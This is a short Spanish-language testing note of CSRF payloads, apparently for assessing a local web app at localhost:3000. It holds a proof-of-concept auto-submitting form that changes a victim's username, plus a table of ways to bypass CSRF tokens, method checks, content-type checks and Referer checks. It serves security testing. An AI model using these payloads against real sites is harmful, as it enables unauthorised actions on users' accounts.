# Payloads — csrf

`findings/<slug>-poc.html`, abierto desde un origen distinto con la sesión de A:
```html
<form action="http://localhost:3000/profile" method="POST">
  <input type="hidden" name="username" value="csrf-poc">
  <button>Enviar</button>
</form>
```
**Éxito:** el nombre de A cambia. Anota navegador, versión y `SameSite` observado.

`localhost` con otro puerto es otro origen pero el **mismo sitio**: `SameSite` no lo
bloquea. No lo presentes como prueba entre sitios.

## Variantes
| Control | Prueba |
|---|---|
| Token | quitarlo, vaciarlo, usar el de otra sesión |
| Método | convertir POST en GET |
| `Content-Type` JSON | enviar `text/plain` con cuerpo JSON |
| `Referer` | `<meta name="referrer" content="no-referrer">` |
